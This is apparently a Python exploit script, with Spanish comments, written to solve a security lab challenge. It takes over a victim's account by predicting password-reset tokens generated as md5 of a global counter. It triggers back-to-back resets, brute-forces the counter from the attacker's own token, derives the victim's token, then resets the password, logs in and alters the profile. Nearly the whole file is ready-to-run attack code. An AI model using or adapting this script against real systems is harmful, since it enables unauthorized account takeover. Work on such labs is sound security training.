#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SnowStorm — Account Takeover por token de reset predecible (token = md5(contador global)).

METODO "SANDWICH" (a prueba de drift del contador):
  1) Dispara el reset de JUAN   -> el servidor le asigna token = md5(k)
  2) Dispara el reset TUYO       -> a vos te asigna token = md5(k+1)   (pegadito, sin gaps)
  3) Vos leés TU token del inbox y lo pegás. El script saca n (tu contador).
  4) El token de Juan es md5(n-1). Con eso reseteás la pass de Juan SIN leer su correo,
     entrás como Juan, le cambiás el nombre a "Soy un idiota" y el servidor te devuelve
     el HASH DE VALIDACION del laboratorio.

Como los dos /forgot/ los dispara el script uno tras otro (milisegundos), nadie se
mete en el medio: tu token = Juan + 1, siempre.

Uso:  pip install requests   &&   python3 snowstorm_attack.py
"""

import hashlib
import sys
import requests

# ───────────────────────────── CONFIG (completar) ─────────────────────────────

# URL base de TU instancia (sin / al final).
BASE_URL = "https://chl-c24ab4de-1004-4972-a1ba-6affa8c91169-snow-storm.softwareseguro.com.ar"

# TU correo (el mismo inbox donde te llegaron los tokens de "Recuperación de clave").
ATTACKER_EMAIL = "mail_usado"

# Correo de la víctima (objetivo del lab).
JUAN_EMAIL = "juan.perez@hacklab.com"

# Nueva contraseña que le vas a poner a Juan.
NEW_PASSWORD = "Attacker#2026!"

# Perfil nuevo de Juan (el objetivo pide el nombre "Soy un idiota").
NEW_PROFILE = {"nombre": "Soy un idiota", "apellido": "Pérez", "pais": "Argentina"}

# Hasta qué valor de n buscar (el contador ronda ~2000; 5M es de sobra y tarda segundos).
MAX_N = 5_000_000

# ───────────────────────────── FUNCIONES ─────────────────────────────

def md5i(n: int) -> str:
    return hashlib.md5(str(n).encode()).hexdigest()

def find_n(token: str, max_n: int):
    token = token.strip().lower()
    for n in range(max_n + 1):
        if md5i(n) == token:
            return n
    return None

def main():
    s = requests.Session()
    s.headers.update({"Content-Type": "application/json"})

    # 1) Reset de JUAN  (el servidor le da token = md5(k))
    print(f"[1] POST /api/forgot/  -> {JUAN_EMAIL}")
    r = s.post(f"{BASE_URL}/api/forgot/", json={"email": JUAN_EMAIL})
    print(f"    HTTP {r.status_code}  {r.text[:160]}")

    # 2) Reset TUYO, pegadito (token = md5(k+1))
    print(f"[2] POST /api/forgot/  -> {ATTACKER_EMAIL}  (inmediatamente despues)")
    r = s.post(f"{BASE_URL}/api/forgot/", json={"email": ATTACKER_EMAIL})
    print(f"    HTTP {r.status_code}  {r.text[:160]}")

    # 3) Leer TU token del inbox y pegarlo
    print("\n>> Revisá tu correo. Te llegó un mail 'Recuperación de clave' con un link")
    print(">>   .../recovery?t=<TOKEN>.  Copiá SOLO el token (32 hex) y pegalo acá.")
    my_token = input("   Tu token: ").strip().lower()

    n_me = find_n(my_token, MAX_N)
    if n_me is None:
        print("[x] No encontre n para tu token. Subi MAX_N o revisa que sea el ultimo mail.")
        sys.exit(1)
    print(f"[3] Tu token -> n = {n_me}.  Entonces el token de Juan = md5({n_me-1})")

    juan_token = md5i(n_me - 1)
    print(f"    token_juan = {juan_token}")

    # 4) Validar y resetear la pass de Juan
    print(f"[4] GET /recovery/?t={juan_token}")
    r = s.get(f"{BASE_URL}/recovery/", params={"t": juan_token})
    print(f"    HTTP {r.status_code}  (200 = token aceptado)")

    print("[5] POST /api/recovery/  (nueva pass de Juan)")
    r = s.post(f"{BASE_URL}/api/recovery/", json={"token": juan_token, "password": NEW_PASSWORD})
    print(f"    HTTP {r.status_code}  {r.text[:160]}")

    # 5) Login como Juan
    print("[6] POST /api/login/  como Juan")
    r = s.post(f"{BASE_URL}/api/login/", json={"username": JUAN_EMAIL, "password": NEW_PASSWORD})
    print(f"    HTTP {r.status_code}  {r.text[:160]}")
    if r.status_code >= 400:
        print("    [!] Login fallo. Probable: alguien pidio un reset entre medio y el")
        print("        token de Juan es md5(n-2). Cambia 'n_me - 1' por 'n_me - 2' y reintenta.")

    # 6) Cambiar nombre y leer el hash de validacion
    print("[7] POST /api/user/update/  (nombre -> 'Soy un idiota')")
    r = s.post(f"{BASE_URL}/api/user/update/", json=NEW_PROFILE)
    print(f"    HTTP {r.status_code}")
    print("\n============ RESPUESTA DEL SERVIDOR (acá está el hash) ============")
    print(r.text)
    print("==================================================================")

if __name__ == "__main__":
    main()
